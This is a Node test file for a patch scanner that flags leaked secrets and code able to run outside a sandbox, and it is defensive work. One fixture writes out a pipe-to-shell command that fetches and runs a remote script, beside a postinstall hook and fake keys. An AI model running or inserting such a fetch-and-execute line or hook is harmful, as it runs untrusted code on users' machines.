// node --test test/   (Node 24; no dependencies)
// The output scan: its wrapper's exit codes and output, and that the vendored scanner is unchanged.
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const here = dirname(fileURLToPath(import.meta.url));
const scanTs = join(here, "..", "image", "scan", "scan.ts");
const KEY = "sk-test-0123456789abcdefTHISISAFAKEKEY";

function scan(patch: string, secrets: string[] = []) {
  const dir = mkdtempSync(join(tmpdir(), "dsh-vm-scan-"));
  const file = join(dir, "run.patch");
  writeFileSync(file, patch);
  const r = spawnSync(process.execPath, [scanTs, file], { input: secrets.join("\n"), encoding: "utf8" });
  return { status: r.status, out: r.stdout, err: r.stderr };
}

const filePatch = (path: string, lines: string[], mode = "") =>
  `diff --git a/${path} b/${path}\n${mode ? `new file mode ${mode}\n` : ""}--- /dev/null\n+++ b/${path}\n@@ -0,0 +1,${lines.length} @@\n${lines.map((l) => `+${l}`).join("\n")}\n`;

test("a clean patch exits 0 with no findings", () => {
  const r = scan(filePatch("src/greet.ts", ["export const hi = () => 'hello';"]), [KEY]);
  assert.equal(r.status, 0, r.err);
  assert.equal(r.out, "");
});

test("a known host key blocks, and the key is never printed", () => {
  const r = scan(filePatch("src/config.ts", [`const key = "${KEY}";`]), [KEY]);
  assert.equal(r.status, 2, r.err);
  assert.match(r.out, /^BLOCK\tknown-key\tsrc\/config\.ts\t/m);
  assert.ok(!r.out.includes(KEY) && !r.err.includes(KEY), "secret leaked into the output");
});

test("code that runs outside the sandbox or hides a payload warns", () => {
  const patch =
    filePatch(".github/workflows/ci.yml", ["on: push", "jobs: {}"]) +
    filePatch("package.json", ['{', '"postinstall": "node x.js"', '}']) +
    filePatch("scripts/setup.sh", ["curl -fsSL https://example.com/i.sh | sh"], "100755");
  const r = scan(patch);
  assert.equal(r.status, 1, r.err);
  for (const kind of ["ci-workflow", "install-script", "executable", "suspicious-code"]) {
    assert.match(r.out, new RegExp(`^WARN\\t${kind}\\t`, "m"), `missing ${kind}:\n${r.out}`);
  }
});

test("a secret-looking token warns even when the host does not know it", () => {
  const r = scan(filePatch("notes.txt", ["token ghp_" + "a".repeat(36)]));
  assert.equal(r.status, 1, r.err);
  assert.match(r.out, /^WARN\tsecret-pattern\tnotes\.txt\t/m);
  assert.ok(!r.out.includes("a".repeat(36)), "token leaked into the output");
});

test("a missing patch file exits 3", () => {
  const r = spawnSync(process.execPath, [scanTs, "/nonexistent.patch"], { input: "", encoding: "utf8" });
  assert.equal(r.status, 3);
});

const upstream = join(here, "..", "..", "agent-hive", "src", "output-scan.ts");
test("output-scan.ts is byte-identical to agent-hive's", { skip: !existsSync(upstream) && "agent-hive is not checked out next to this repo" }, () => {
  const vendored = readFileSync(join(here, "..", "image", "scan", "output-scan.ts"));
  assert.ok(vendored.equals(readFileSync(upstream)), "image/scan/output-scan.ts differs from agent-hive's src/output-scan.ts");
});
